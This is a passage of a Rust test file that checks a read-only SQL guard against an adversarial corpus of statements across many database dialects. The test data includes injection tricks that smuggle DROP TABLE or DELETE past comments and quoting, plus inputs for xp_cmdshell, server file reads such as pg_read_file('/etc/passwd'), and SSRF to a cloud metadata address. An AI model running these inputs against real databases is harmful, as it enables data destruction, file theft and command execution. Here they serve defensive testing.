//! The guard's adversarial corpus. (SAFE-010)
//!
//! Every way we know of to sneak a change past a read-only check belongs
//! here. When a new trick is found, add it to the right list first, watch
//! the test fail, then fix the guard.
//!
//! Every case is also a case for the language server: its diagnostics must
//! reach the guard's verdict on the same text (EDIT-007), and it must read
//! every prefix of the case, as an editor shows it being typed, without a
//! panic. So `classify` and `classify_in` below check all three.

#[path = "common/timing.rs"]
mod timing;

use gridpnt::guard::{self, Kind, QueryLanguage, Verdict};
use gridpnt::lsp::analysis::analyze_as;

/// The guard's verdict on `text`, after checking that the language
/// server's diagnostics agree with it and that it reads every prefix.
fn classify_in(language: QueryLanguage, text: &str) -> Verdict {
    every_prefix_reads(language, text);
    let verdict = guard::classify_in(language, text);
    let statements = gridpnt::lsp::guard_verdicts(language, text);
    match statements.as_slice() {
        // Nothing to run: the guard must not let the text through either.
        [] => assert!(
            !verdict.allowed_read_only(),
            "\n  no statement found, but the guard allows: {text:?}"
        ),
        // One statement: the diagnostic is the guard's verdict, word for word.
        [(_, found)] => assert_eq!(found, &verdict, "\n  diagnostics disagree with the guard on: {text:?}"),
        // Several: the guard must refuse the text as a whole, so a text it
        // accepts is never shown as more than one statement.
        _ => assert!(
            !verdict.allowed_read_only() && !verdict.is_confirmed_write(),
            "\n  split into {} statements, but the guard accepts: {text:?}",
            statements.len()
        ),
    }
    verdict
}

fn classify(sql: &str) -> Verdict {
    classify_in(QueryLanguage::Sql, sql)
}

/// The language server reads each prefix of `text` into a tree that
/// prints back to it. Every prefix of a case up to 2 KB is read; a longer
/// case (thousands of nested brackets, a 2 MiB string) is sampled evenly,
/// keeping the text read to some 2 MB, so the corpus stays quick to run.
///
/// Reading such a long case must also grow linearly with its length: the
/// whole takes about as long as its first sixteenth read sixteen times
/// (`timing::assert_linear`), rather than the 16 times as long a reader
/// quadratic in nesting or in the length of a string would take.
fn every_prefix_reads(language: QueryLanguage, text: &str) {
    let len = text.len() as u64;
    let step = (len * len / 4_000_000).max(1) as usize;
    let ends = text.char_indices().map(|(at, _)| at).step_by(step).chain([text.len()]);
    for end in ends {
        let prefix = &text[..end];
        let read = analyze_as(language, prefix);
        assert_eq!(read.tree.text(), prefix, "\n  the tree lost text of: {prefix:?}");
    }
    if step > 1 {
        let mut sixteenth = text.len() / 16;
        while !text.is_char_boundary(sixteenth) {
            sixteenth -= 1;
        }
        let shown: String = text.chars().take(40).collect();
        let what = format!("{shown:?}…, {} bytes", text.len());
        timing::assert_linear(
            &what,
            16,
            || {
                analyze_as(language, &text[..sixteenth]);
            },
            || {
                analyze_as(language, text);
            },
        );
    }
}

fn check(cases: &[&str], expected: Kind) {
    for sql in cases {
        let verdict = classify(sql);
        assert_eq!(verdict.kind, expected, "\n  sql: {sql}\n  reason: {}", verdict.reason);
    }
}

/// Run `cases` and require that none is allowed in read-only mode,
/// whatever kind the guard assigns.
fn check_refused(cases: &[&str]) {
    for sql in cases {
        let verdict = classify(sql);
        assert!(!verdict.allowed_read_only(), "\n  allowed but must be refused: {sql}");
    }
}

#[test]
fn advancing_a_sequence_is_a_write_in_every_dialect() {
    check(
        &[
            // PostgreSQL, DuckDB, MariaDB
            "SELECT nextval('orders_id_seq')",
            "SELECT setval('orders_id_seq', 1)",
            "SELECT * FROM t WHERE id = NEXTVAL ('s')",
            // Standard SQL, SQL Server, Db2, H2, Couchbase SQL++
            "SELECT NEXT VALUE FOR s",
            "select next value for dbo.s as id",
            // Db2 and Couchbase SQL++
            "SELECT NEXTVAL FOR s",
            // Oracle, Snowflake, SAP HANA
            "SELECT s.NEXTVAL FROM dual",
            "SELECT app.s.nextval",
            // Quoting the name changes nothing.
            "SELECT \"nextval\"('s')",
            "SELECT \"setval\"('s', 1000)",
            "SELECT \"pg_catalog\".\"setval\"('s', 1)",
            "SELECT `nextval`('s')",
            "SELECT \"S\".\"NEXTVAL\" FROM dual",
        ],
        Kind::Write,
    );
    // Reading where a sequence stands, and words that only look alike.
    check(
        &[
            "SELECT currval('s')",
            "SELECT PREV VALUE FOR s",
            "SELECT next_value, nextvalue FROM t",
            "SELECT * FROM t FETCH NEXT 5 ROWS ONLY",
            "SELECT * FROM t WHERE status = 'NEXT VALUE FOR s'",
            "SELECT \"nextval\" FROM t",
        ],
        Kind::Read,
    );
}

#[test]
fn couchbase_sqlpp_reads_are_reads() {
    check(
        &[
            "SELECT RAW name FROM people",
            "SELECT META(p).id, p.* FROM people AS p",
            "SELECT * FROM `travel-sample`.inventory.airline LIMIT 5",
            "SELECT t FROM people UNNEST tags AS t",
            "SELECT x FROM people LET x = 1",
            "SELECT * FROM people p NEST orders o ON KEYS p.order_ids",
            "SELECT name FROM people WHERE ANY t IN tags SATISFIES t = \"math\" END",
            "SELECT * FROM people USE KEYS \"ada\"",
            "SELECT * FROM people USE INDEX (by_name USING GSI) WHERE name = \"Ada\"",
            // MySQL's index hint reads the same way.
            "SELECT * FROM t USE INDEX (i) WHERE a = 1",
            "SELECT * FROM people WHERE name = \"DELETE FROM x\"",
            "EXPLAIN SELECT * FROM people",
        ],
        Kind::Read,
    );
}

#[test]
fn couchbase_sqlpp_writes_and_admin_statements_are_refused() {
    check_refused(&[
        "UPSERT INTO people (KEY, VALUE) VALUES (\"x\", {})",
        "INSERT INTO people (KEY k, VALUE v) SELECT \"x\" AS k, {} AS v",
        "MERGE INTO people p USING orders o ON KEY o.pid WHEN MATCHED THEN DELETE",
        "UPDATE people SET age = 1",
        "DELETE FROM people",
        "EXECUTE FUNCTION wipe()",
        "PREPARE p1 FROM SELECT 1",
        "EXECUTE p1",
        "INFER people",
        "ADVISE SELECT * FROM people",
        "UPDATE STATISTICS FOR people(name)",
        "CREATE INDEX i ON people(name)",
        "BUILD INDEX ON people(i)",
        "CREATE SEQUENCE s",
        "START TRANSACTION",
        "SELECT NEXT VALUE FOR s",
        // Only USE KEYS and USE INDEX are hints inside a read.
        "USE people",
        "SELECT * FROM people USE people",
        "SELECT 1 FROM t USE",
        // In SQL Server these switch to a database named KEYS or INDEX.
        "SELECT 1 USE KEYS",
        "SELECT 1 USE KEYS SELECT 2",
        "SELECT * FROM t USE INDEX",
        "SELECT * FROM t USE INDEX SELECT 2",
        // An array of keys reads differently across databases (`[x]` quotes a
        // name in SQL Server), so the shared guard refuses it.
        "SELECT * FROM people USE KEYS [\"ada\", \"grace\"]",
    ]);
}

#[test]
fn plain_reads_are_allowed() {
    check(
        &[
            "SELECT 1",
            "select * from t",
            "SELECT * FROM t;",
            "  \n\t SELECT * FROM t ; \n ",
            "SELECT * FROM t; ;",
            "VALUES (1), (2)",
            "WITH x AS (SELECT 1) SELECT * FROM x",
            "(SELECT 1)",
            "SELECT a FROM t WHERE b = 'it''s'",
            "SELECT \"weird \"\"name\"\"\" FROM t",
            "SELECT `back``tick` FROM t",
            "SELECT [my column] FROM t",
            "SELECT arr[1] FROM t",
            "SELECT arr [1] FROM t",
            // SQL Server column names often hold spaces, brackets and commas.
            "SELECT [Amount (USD)], [Last, First] FROM t",
            // A list of numbers in DuckDB; a column name elsewhere.
            "SELECT [1, 2] AS numbers",
            "SELECT $1, $name",
            "EXPLAIN SELECT * FROM t",
            "EXPLAIN QUERY PLAN SELECT * FROM t",
            "EXPLAIN ANALYZE SELECT * FROM t",
            "SHOW TABLES",
            "SHOW CREATE TABLE t",
            "SHOW GRANTS",
            "SHOW GRANT ON TABLE t",
            "DESCRIBE t",
            "DESCRIBE QUERY SELECT 1",
            "-- leading comment\nSELECT 1",
            "SELECT 1 -- windows line break\r\nFROM t",
            "\u{feff}SELECT 1",
            "/* leading */ SELECT 1 /* trailing */",
            "SELECT /*+ BROADCAST(t) */ * FROM t",
            "SELECT 1 -- trailing comment",
            "SELECT 1 --",
            "SELECT 1 --\nFROM t",
            "SELECT 1 --\r\nFROM t",
            "SELECT 1 -- ünïcode ☃ and a \\ that ends nothing\nFROM t",
            "SELECT $name, $1 FROM t WHERE s = '☃$'",
        ],
        Kind::Read,
    );
}

#[test]
fn change_words_inside_strings_names_and_comments_do_not_count() {
    check(
        &[
            "SELECT 'DROP TABLE t'",
            "SELECT 'a; DELETE FROM t'",
            "SELECT \"delete\" FROM t",
            "SELECT `update` FROM t",
            "SELECT [insert] FROM t",
            "SELECT 1 -- ; DROP TABLE t",
            "SELECT 1 /* ; DROP TABLE t */",
            "SELECT replace(name, 'a', 'b') FROM t",
            "SELECT updated_at, deleted, created_by FROM t",
        ],
        Kind::Read,
    );
}

#[test]
fn writes_are_recognised() {
    check(
        &[
            "INSERT INTO t VALUES (1)",
            "insert into t values (1)",
            "UPDATE t SET a = 1",
            "DELETE FROM t",
            "REPLACE INTO t VALUES (1)",
            "MERGE INTO t USING s ON t.id = s.id WHEN MATCHED THEN DELETE",
            "/* hi */ DELETE FROM t",
            "-- hi\nDELETE FROM t",
            "EXPLAIN DELETE FROM t",
            "EXPLAIN ANALYZE DELETE FROM t",
        ],
        Kind::Write,
    );
}

#[test]
fn writes_hidden_inside_reads_are_recognised() {
    check(
        &[
            "WITH x AS (SELECT 1) DELETE FROM t",
            "WITH x AS (SELECT 1) INSERT INTO t SELECT * FROM x",
            "WITH gone AS (DELETE FROM t RETURNING *) SELECT * FROM gone",
            "SELECT * INTO copy FROM t",
            "SELECT * FROM t FOR UPDATE",
            "SELECT 1 REPLACE INTO t VALUES (1)",
            "(((DELETE FROM t)))",
            "SELECT 1 UNION SELECT 2 /* x */ DELETE FROM t",
            // Write words hidden after SHOW / DESCRIBE / DESC.
            "SHOW TABLES DELETE FROM t",
            "DESC t DELETE FROM t",
            "DESCRIBE QUERY DELETE FROM t",
        ],
        Kind::Write,
    );

    // Semicolon-less T-SQL DDL smuggling must NOT be accepted as a confirmed single write.
    check(
        &[
            "SELECT 1 DROP TABLE t",
            "SELECT 1 DENY SELECT ON t TO u",
            "SHOW CREATE TABLE t DROP TABLE x",
            "DESCRIBE t DROP TABLE x",
            // Non-ASCII after `$name` must not swallow the following keyword into the parameter token.
            "SELECT $a\u{a0}DROP TABLE t",
        ],
        Kind::Multiple,
    );

    // Session/admin commands and server-filesystem function calls smuggled inside
    // reads must be refused in ALL modes (including write = on and propose_statement).
    check(
        &[
            "SELECT 1 EXEC sp_who",
            "SELECT 1 EXEC xp_cmdshell 'whoami'",
            "SELECT 1 DBCC CHECKDB",
            "SELECT 1 SHUTDOWN",
            "SELECT 1 BACKUP DATABASE app TO DISK = '/tmp/x'",
            "SELECT 1 WAITFOR DELAY '00:00:10'",
            "SELECT 1 COMMIT",
            "SELECT 1 USE master",
            "SELECT 1 SET ROWCOUNT 0",
            "SELECT * FROM OPENROWSET('SQLNCLI', 'x', 'DELETE FROM t')",
            "SELECT pg_read_file('/etc/passwd')",
            "SELECT \"pg_read_file\"('/etc/passwd')",
            "SELECT pg_catalog.\"pg_read_file\"('/etc/passwd')",
            "SELECT pg_ls_dir('/etc')",
            "SELECT lo_export(1234, '/tmp/pwn')",
            "SELECT load_extension('/tmp/evil.so')",
            "SELECT load_file('/etc/passwd')",
            "SELECT `load_file`('/etc/passwd')",
            "SELECT * FROM t INTO OUTFILE '/tmp/x'",
            "SELECT * FROM t INTO DUMPFILE '/tmp/x'",
            // Snowflake SYSTEM$* administrative / side-effect / exfiltration calls.
            "SELECT SYSTEM$CANCEL_QUERY('00000000-0000-0000-0000-000000000000')",
            "SELECT \"SYSTEM$CANCEL_QUERY\"('00000000-0000-0000-0000-000000000000')",
            "SELECT SYSTEM$ABORT_SESSION(12345)",
            "SELECT SYSTEM$SEND_EMAIL('int', 'a@b.com', 's', 'body')",
            "SELECT SYSTEM$PIPE_FORCE_RESUME('my_pipe')",
            "SELECT SYSTEM$WAIT(60)",
            "SELECT SYSTEM$FUTURE_MUTATING_OP('x')",
        ],
        Kind::Session,
    );

    // Column names that match dangerous function names without `(` remain readable,
    // as do read-only Snowflake SYSTEM$ inspection helpers.
    check(
        &[
            "SELECT pg_read_file, load_extension, load_file, outfile FROM audit_cols",
            "SELECT \"pg_read_file\", `load_file` FROM audit_cols",
            "SELECT SYSTEM$TYPEOF(v) FROM t",
            "SELECT SYSTEM$CLUSTERING_INFORMATION('orders')",
            "SELECT SYSTEM$STREAM_HAS_DATA('my_stream')",
            "SELECT \"SYSTEM$CANCEL_QUERY\" FROM metadata_table",
        ],
        Kind::Read,
    );
}

#[test]
fn structure_changes_are_recognised() {
    check(
        &[
            "CREATE TABLE t (a int)",
            "DROP TABLE t",
            "ALTER TABLE t ADD COLUMN b int",
            "TRUNCATE TABLE t",
            "GRANT SELECT ON t TO someone",
            "CREATE TABLE copy AS SELECT * FROM t",
        ],
        Kind::Ddl,
    );
}

#[test]
fn session_changes_are_recognised() {
    check(
        &[
            "BEGIN",
            "COMMIT",
            "ROLLBACK",
            "SET search_path = x",
            "USE other",
            "PRAGMA journal_mode = DELETE",
            "PRAGMA query_only = OFF",
            "PRAGMA writable_schema = ON",
            "ATTACH DATABASE 'x.db' AS x",
            "VACUUM",
            "FLUSH PRIVILEGES",
            "UNLOCK TABLES",
            "HANDLER t OPEN",
            "PREPARE s FROM 'DROP TABLE t'",
            "DEALLOCATE PREPARE s",
            "EXPLAIN (ANALYZE, BUFFERS) DELETE FROM t",
        ],
        Kind::Session,
    );
}

#[test]
fn more_than_one_statement_is_refused() {
    check(
        &[
            "SELECT 1; SELECT 2",
            "SELECT 1; DROP TABLE t",
            // The escape from a read-only transaction.
            "COMMIT; DROP TABLE t",
            "SELECT 1; COMMIT; DELETE FROM t; BEGIN",
            "SELECT 1;\n-- comment\nDELETE FROM t",
            "SELECT 'a'; DELETE FROM t; -- '",
        ],
        Kind::Multiple,
    );
}

#[test]
fn nothing_to_run_is_empty() {
    check(
        &["", "   ", ";", ";;;", "-- only a comment", "/* only a comment */"],
        Kind::Empty,
    );
}

#[test]
fn unrecognised_statements_are_unknown() {
    check(
        &[
            "CALL do_something()",
            "EXEC sp_who",
            "DO $x$ BEGIN END $x$",
            "FROBNICATE everything",
            "1 + 1",
            "'SELECT 1'",
            "EXPLAIN",
        ],
        Kind::Unknown,
    );
}

/// Text that two databases would read differently. One would see a harmless
/// string or comment; another would see a second statement.
#[test]
fn text_that_databases_read_differently_is_unknown() {
    check(
        &[
            // Backslash-quote: escaped quote in some, end of string in others.
            r"SELECT 'a\'; DROP TABLE t; --'",
            r#"SELECT "a\"; DROP TABLE t; --""#,
            // Nested comment: ends at the first `*/` in some, the second in others.
            "SELECT 1 /* /* */ ; DROP TABLE t; -- */",
            // MySQL runs the inside of this comment.
            "SELECT 1 /*! ; DROP TABLE t */",
            "/*!50000 DROP TABLE t */",
            // `[...]` is a name in some and an array index/constructor in others.
            "SELECT [']; DROP TABLE t; --']",
            "SELECT [a; DROP TABLE t; --]",
            "SELECT [a]] DROP TABLE t]",
            "SELECT ARRAY[pg_read_file(chr(47))]",
            "SELECT ARRAY[pg_catalog.pg_read_file(chr(47))]",
            "SELECT ARRAY[(DELETE FROM t RETURNING id)]",
            // Dollar-quoted string in PostgreSQL only.
            "SELECT $$ ' $$; DROP TABLE t; --'",
            "SELECT $tag$ ' $tag$; DROP TABLE t; --'",
            // `#` starts a comment in MySQL only.
            "SELECT 1 # '\n; DROP TABLE t; -- '",
            // `--` without following whitespace is NOT a comment in MySQL.
            "SELECT 1--1",
            "SELECT 1--DELETE FROM t",
            "SELECT 1 --foo\nDELETE FROM t",
            "SELECT 1--comment",
            "SELECT 'a'; DELETE FROM t; --'",
            // PostgreSQL, SQL Server, and DuckDB end `--` comments only at `\n` or `\r`,
            // so the quote or keyword after these separators is read differently across engines.
            "SELECT 1 -- x\u{2028}'\n; DROP TABLE t; -- '",
            "SELECT 1 -- x\u{2029}'\n; DROP TABLE t; -- '",
            "SELECT 1 -- x\u{0085}'\n; DROP TABLE t; -- '",
            "SELECT 1 -- hi\u{0085}DELETE FROM t",
            "SELECT 1 -- hi\u{2028}DELETE FROM t",
            "SELECT 1 -- hi\u{2029}DELETE FROM t",
            // SQLite and MySQL end them only at `\n`.
            "SELECT 1 -- x\r'\n; DROP TABLE t; -- '",
            "SELECT 1 -- hi\rDELETE FROM t",
            "DESCRIBE t -- x\rDROP TABLE t",
            // Databricks continues a comment after a trailing backslash.
            "SELECT 1 -- x\\\n'\n; DROP TABLE t; -- '",
            "SELECT 1 -- x\\\r\n'\n; DROP TABLE t; -- '",
            // MySQL needs an ASCII space after `--`.
            "SELECT 1 --\u{a0}x",
            // In PostgreSQL and DuckDB any character beyond ASCII can be part
            // of a dollar-quote tag.
            "SELECT $☃$ ' $☃$; DROP TABLE t; -- '",
            "SELECT $a\u{2028}$ ' $a\u{2028}$; DROP TABLE t; -- '",
            "SELECT $é_1$ ' $é_1$; DROP TABLE t; -- '",
            // `//` starts a single-line comment in Snowflake only.
            "SELECT 1 // '\n; DROP TABLE t; -- '",
            "SELECT 1 // comment",
        ],
        Kind::Unknown,
    );
}

/// Apache AGE takes Cypher only as a dollar-quoted string inside `cypher()`.
/// The guard refuses it as it refuses every dollar quote, and says why in
/// AGE's own terms; a dollar quote elsewhere keeps the plain refusal.
#[test]
fn age_cypher_calls_are_refused_with_their_own_reason() {
    const AGE: &str =
        "gridpnt runs Apache AGE for browsing and plain SQL only, and does not run cypher() graph queries";
    for sql in [
        "SELECT * FROM cypher('social', $$ MATCH (n:Person) RETURN n $$) AS (n agtype)",
        "select * from ag_catalog.cypher('g', $q$ MATCH (n) RETURN n $q$) as (n agtype)",
        "SELECT * FROM CYPHER ( 'g' , $$ CREATE (n) $$ ) AS (n agtype)",
    ] {
        let verdict = classify(sql);
        assert_eq!(verdict.kind, Kind::Unknown, "{sql}");
        assert!(!verdict.allowed_read_only() && !verdict.is_confirmed_write(), "{sql}");
        assert_eq!(verdict.reason, AGE, "{sql}");
    }
    for sql in ["SELECT $$ cypher( $$", "SELECT cypher('g'); SELECT $$ x $$"] {
        let verdict = classify(sql);
        assert_eq!(verdict.kind, Kind::Unknown, "{sql}");
        assert!(verdict.reason.contains("dollar-quoted"), "{sql}: {}", verdict.reason);
    }
}

#[test]
fn malformed_text_is_unknown() {
    check(
        &[
            "SELECT 'never closed",
            "SELECT \"never closed",
            "SELECT `never closed",
            "SELECT [never closed",
            "SELECT 1 /* never closed",
            "SELECT 1\0; DROP TABLE t",
            "SELECT 1 -- hi\0DROP TABLE t",
            "SELECT 1 /* hi\0 */",
            "SELECT 'hi\0'",
            "SELECT 1 \u{1b}[2J",
        ],
        Kind::Unknown,
    );
}

/// Whatever kind these get, they must never run in read-only mode.
#[test]
fn nothing_but_reads_is_allowed() {
    check_refused(&[
        "DELETE FROM t",
        "\u{feff}DELETE FROM t",
        "SELECT 1; DELETE FROM t",
        "SELECT 1 -- hi\r; DROP TABLE t",
        "WITH x AS (SELECT 1) DELETE FROM t",
        "PRAGMA query_only = OFF",
        "COMMIT",
        "",
        "CALL p()",
        r"SELECT 'a\'; DROP TABLE t; --'",
        "SeLeCt 1 ; dElEtE fRoM t",
        "SELECT 1\u{2028}; DROP TABLE t",
        "ＤＲＯＰ TABLE t",
    ]);
}

#[test]
fn duckdb_commands_are_refused() {
    check_refused(&[
        "COPY people TO 'people.csv'",
        "EXPORT DATABASE 'backup'",
        "IMPORT DATABASE 'backup'",
        "ATTACH 'other.duckdb' AS other",
        "DETACH other",
        "INSTALL parquet",
        "LOAD parquet",
        "SET threads = 2",
        "RESET threads",
        "PRAGMA version",
        "CHECKPOINT",
        "CALL checkpoint()",
        "USE other",
        "PREPARE s AS SELECT 1",
        "EXECUTE s",
        "EXPLAIN ANALYZE COPY people TO 'people.csv'",
        ".tables",
        ".read commands.sql",
        "FROM people SELECT id",
    ]);
}

#[test]
fn snowflake_commands_and_reads_are_classified() {
    check(
        &[
            "SELECT 'https://example.com' AS url",
            "SHOW TERSE DATABASES",
            "SHOW SCHEMAS IN DATABASE \"MY_DB\"",
            "SHOW TABLES IN SCHEMA \"MY_DB\".\"PUBLIC\"",
            "SHOW PRIMARY KEYS IN TABLE \"MY_DB\".\"PUBLIC\".\"ORDERS\"",
            "SHOW IMPORTED KEYS IN TABLE \"MY_DB\".\"PUBLIC\".\"ORDERS\"",
            "DESCRIBE TABLE \"MY_DB\".\"PUBLIC\".\"ORDERS\"",
            "EXPLAIN USING TEXT SELECT 1",
            "EXPLAIN USING JSON SELECT * FROM orders",
        ],
        Kind::Read,
    );
    check(&["UNDROP TABLE orders"], Kind::Ddl);
    check_refused(&[
        "PUT file:///tmp/a.csv @my_stage",
        "GET @my_stage file:///tmp/",
        "REMOVE @my_stage/a.csv",
        "COPY INTO orders FROM @my_stage",
        "EXECUTE IMMEDIATE 'DROP TABLE orders'",
        "EXPLAIN USING TEXT DELETE FROM orders",
        "UNDROP TABLE orders",
        "SELECT 1 // ';\nDELETE FROM orders; -- '",
    ]);
}

#[test]
fn clickhouse_commands_and_table_functions_are_classified() {
    // Legitimate ClickHouse reads (including `system.tables` and columns named `url`/`file`/`cluster`).
    check(
        &[
            "SELECT name, engine FROM system.tables WHERE database = 'default'",
            "SELECT url, file, cluster, s3 FROM events LIMIT 10",
            "EXPLAIN AST SELECT 1",
            "EXPLAIN SYNTAX SELECT 1",
            "EXPLAIN PIPELINE SELECT 1",
            "EXPLAIN ESTIMATE SELECT * FROM events",
        ],
        Kind::Read,
    );
    // ClickHouse DDL / table exchange.
    check(&["EXCHANGE TABLES a AND b"], Kind::Ddl);
    // ClickHouse admin commands and external-I/O / SSRF table functions must never run.
    check(
        &[
            "SYSTEM FLUSH LOGS",
            "SYSTEM RELOAD DICTIONARIES",
            "KILL QUERY WHERE query_id = 'abc'",
            "OPTIMIZE TABLE events FINAL",
            "BACKUP TABLE events TO Null",
            "RESTORE TABLE events FROM Null",
            "SELECT * FROM file('/etc/passwd', 'LineAsString')",
            "SELECT * FROM url('http://169.254.169.254/latest/meta-data/', 'RawBLOB')",
            "SELECT * FROM s3('https://bucket.s3.amazonaws.com/k.parquet')",
            "SELECT * FROM gcs('https://storage.googleapis.com/b/f.parquet')",
            "SELECT * FROM azureBlobStorage('https://acct.blob.core.windows.net/c/f')",
            "SELECT * FROM remote('10.0.0.1', default, secret)",
            "SELECT * FROM remoteSecure('10.0.0.1', default, secret)",
            "SELECT * FROM executable('cat /etc/passwd', 'LineAsString', 'line String')",
            "SELECT * FROM mysql('10.0.0.1:3306', 'db', 't', 'u', 'p')",
            "SELECT * FROM postgresql('10.0.0.1:5432', 'db', 't', 'u', 'p')",
            "SELECT * FROM \"file\"('/etc/passwd', 'LineAsString')",
            "SELECT * FROM `url`('http://127.0.0.1:8080')",
            "SELECT 1 FORMAT TabSeparated INTO OUTFILE '/tmp/pwn'",
        ],
        Kind::Session,
    );
}

#[test]
fn unguarded_update_and_delete_without_where_are_flagged() {
    for risky in [
        "DELETE FROM people",
        "UPDATE people SET age = 0",
        // A WHERE inside a CTE or subquery must NOT hide a missing outer WHERE.
        "WITH c AS (SELECT id FROM people WHERE age > 10) DELETE FROM people",
        "UPDATE people SET age = (SELECT max(age) FROM people WHERE id = 1)",
        "WITH gone AS (DELETE FROM people RETURNING *) SELECT * FROM gone",
    ] {
        let v = classify(risky);
        assert_eq!(v.kind, Kind::Write, "{risky}");
        assert!(v.missing_where, "expected missing_where=true for: {risky}");
    }

    for scoped in [
        "DELETE FROM people WHERE id = 1",
        "UPDATE people SET age = 40 WHERE name = 'Ada'",
        "WITH c AS (SELECT 1) DELETE FROM people WHERE id IN (SELECT 1 FROM c)",
        "INSERT INTO people (name) VALUES ('x')",
        "CREATE TABLE t (a int)",
    ] {
        let v = classify(scoped);
        assert!(v.is_confirmed_write(), "{scoped}");
        assert!(!v.missing_where, "expected missing_where=false for: {scoped}");
    }
}

#[test]
fn oracle_blocks_and_privileged_packages_cannot_run_in_either_mode() {
    for sql in [
        "BEGIN NULL; END;",
        "DECLARE n INTEGER; BEGIN NULL; END;",
        "EXECUTE IMMEDIATE 'SELECT 1 FROM dual'",
        "SELECT SYS.DBMS_SCHEDULER.some_member() FROM dual",
        "SELECT dbms_sql.open_cursor FROM dual",
        "SELECT DBMS_PIPE.receive_message('x') FROM dual",
        "SELECT DBMS_LOCK.request(1) FROM dual",
        "SELECT DBMS_OUTPUT.get_line() FROM dual",
        "SELECT DBMS_XMLQUERY.getxml('x') FROM dual",
        "SELECT UTL_FILE.is_open(f) FROM dual",
        "SELECT \"SYS\".\"UTL_HTTP\" /* comment */ .\"REQUEST\"('x') FROM dual",
        "SELECT UTL_TCP.available(c) FROM dual",
        "SELECT UTL_SMTP.open_connection('x') FROM dual",
        "SELECT UTL_INADDR.get_host_name() FROM dual",
        "SELECT HTTPURITYPE('x').getclob() FROM dual",
        "SELECT ARRAY[UTL_HTTP.request('x')]",
        "CREATE PROCEDURE p AS BEGIN NULL",
        "SELECT 1 FROM dual EXECUTE IMMEDIATE 'x'",
        "INSERT INTO log_table SELECT UTL_HTTP.request('x') FROM dual",
        "CREATE TABLE t AS SELECT \"HTTPURITYPE\"('x').getclob() FROM dual",
        "WITH FUNCTION f RETURN NUMBER IS BEGIN RETURN 1; END; SELECT f FROM dual",
    ] {
        let v = classify(sql);
        assert!(!v.allowed_read_only() && !v.is_confirmed_write(), "{sql}: {v:?}");
    }
    check(&["SELECT 'UTL_HTTP.request(x)', dbms_sql FROM labels"], Kind::Read);
}

/// Each query language has its own classifier, so a read in one language is
/// not taken as a read in another, and SQL keeps its own rules. (D-032)
#[test]
fn each_language_is_checked_by_its_own_classifier() {
    assert_eq!(classify_in(QueryLanguage::Sql, "SELECT 1"), classify("SELECT 1"));
    assert!(!classify_in(QueryLanguage::Sql, "FROM people | LIMIT 1").allowed_read_only());
    for (language, text) in [
        (QueryLanguage::Cypher, "SELECT 1"),
        (QueryLanguage::Cypher, "GET key"),
        (QueryLanguage::Redis, "MATCH (n) RETURN n"),
        (QueryLanguage::Redis, "SELECT 1"),
        (QueryLanguage::Mql, "GET key"),
        (QueryLanguage::Mql, "MATCH (n) RETURN n"),
        (QueryLanguage::Sql, "db.people.find({})"),
        (QueryLanguage::PartiQl, "people | take 10"),
        (QueryLanguage::PartiQl, "{\"collection\": \"people\"}"),
        (QueryLanguage::Kql, "SELECT * FROM \"people\""),
        (QueryLanguage::Kql, "{\"collection\": \"people\"}"),
        (QueryLanguage::Firestore, "SELECT * FROM people"),
        (QueryLanguage::Firestore, "people | take 10"),
        (QueryLanguage::InfluxQl, "people | take 10"),
        (QueryLanguage::InfluxQl, "rate(http_requests_total[5m])"),
        (QueryLanguage::PromQl, "SELECT * FROM people"),
        (QueryLanguage::PromQl, "SHOW DATABASES"),
        (QueryLanguage::PromQl, "{\"collection\": \"people\"}"),
        (QueryLanguage::SurrealQl, "FOR doc IN people RETURN doc"),
        (QueryLanguage::SurrealQl, "{\"selector\": {}}"),
        (QueryLanguage::Aql, "SELECT * FROM people"),
        (QueryLanguage::Aql, "{\"selector\": {}}"),
        (QueryLanguage::Mango, "SELECT * FROM people"),
        (QueryLanguage::Mango, "FOR doc IN people RETURN doc"),
        (QueryLanguage::Vector, "SELECT * FROM people"),
        (QueryLanguage::Vector, r#"{"selector": {}}"#),
        (QueryLanguage::LogQl, "SELECT * FROM people"),
        (QueryLanguage::LogQl, "people | take 10"),
        (QueryLanguage::LogQl, "{\"collection\": \"people\"}"),
        (QueryLanguage::LogQl, "up"),
        (QueryLanguage::LogQl, "fields @timestamp | sort @timestamp desc"),
        (QueryLanguage::LogsQl, "SELECT * FROM people"),
        (QueryLanguage::LogsQl, "rate(http_requests_total[5m])"),
        (QueryLanguage::LogsQl, "{\"collection\": \"people\"}"),
        (QueryLanguage::LogsQl, "people | take 10"),
        (QueryLanguage::LogsQl, "db.people.find({})"),
        (QueryLanguage::LogsInsights, "SELECT * FROM people"),
        (QueryLanguage::LogsInsights, "{app=\"api\"} |= \"error\""),
        (QueryLanguage::LogsInsights, "people | take 10"),
        (QueryLanguage::LogsInsights, "error | stats count() by (level)"),
        (QueryLanguage::PromQl, "{app=\"api\"} |= \"error\""),
        (QueryLanguage::Spl, "SELECT * FROM people"),
        (QueryLanguage::Spl, "{app=\"api\"} |= \"error\""),
        (QueryLanguage::Spl, "people | take 10"),
        (QueryLanguage::Spl, "rate(http_requests_total[5m])"),
        (QueryLanguage::Spl, "MATCH (n) RETURN n"),
        (
            QueryLanguage::Spl,
            "fields @timestamp | sort @timestamp desc | limit 20",
        ),
        (QueryLanguage::LogsInsights, "index=web | stats count by host"),
        (QueryLanguage::LogQl, "index=web | stats count by host"),
        (QueryLanguage::Kql, "index=web | stats count by host"),
        (QueryLanguage::Sparql, "SELECT * FROM people"),
        (QueryLanguage::Sparql, "people | take 10"),
        (QueryLanguage::Sparql, "MATCH (n) RETURN n"),
        (QueryLanguage::Solr, "people | take 10"),
        (QueryLanguage::Solr, "{app=\"api\"} |= \"error\""),
        (QueryLanguage::Solr, "db.people.find({})"),
        (QueryLanguage::Solr, "MATCH (n) RETURN n"),
        (QueryLanguage::Solr, "{\"selector\": {}}"),
        (QueryLanguage::A1, "SELECT * FROM people"),
        (QueryLanguage::A1, "{\"path\": \"people\"}"),
        (QueryLanguage::A1, "people | take 10"),
        (QueryLanguage::A1, "db.people.find({})"),
        (QueryLanguage::Soql, "People!A1:B2"),
        (QueryLanguage::Soql, "{\"path\": \"people\"}"),
        (QueryLanguage::Soql, "MATCH (n) RETURN n"),
        (QueryLanguage::Soql, "FROM people | LIMIT 1"),
        (QueryLanguage::Rtdb, "SELECT Id FROM Account"),
        (QueryLanguage::Rtdb, "People!A1:B2"),
        (QueryLanguage::Rtdb, "{\"selector\": {}}"),
        (QueryLanguage::Rtdb, "{\"collection\": \"people\"}"),
        (QueryLanguage::Sql, "People!A1:B2"),
        (QueryLanguage::Firestore, "{\"path\": \"people\"}"),
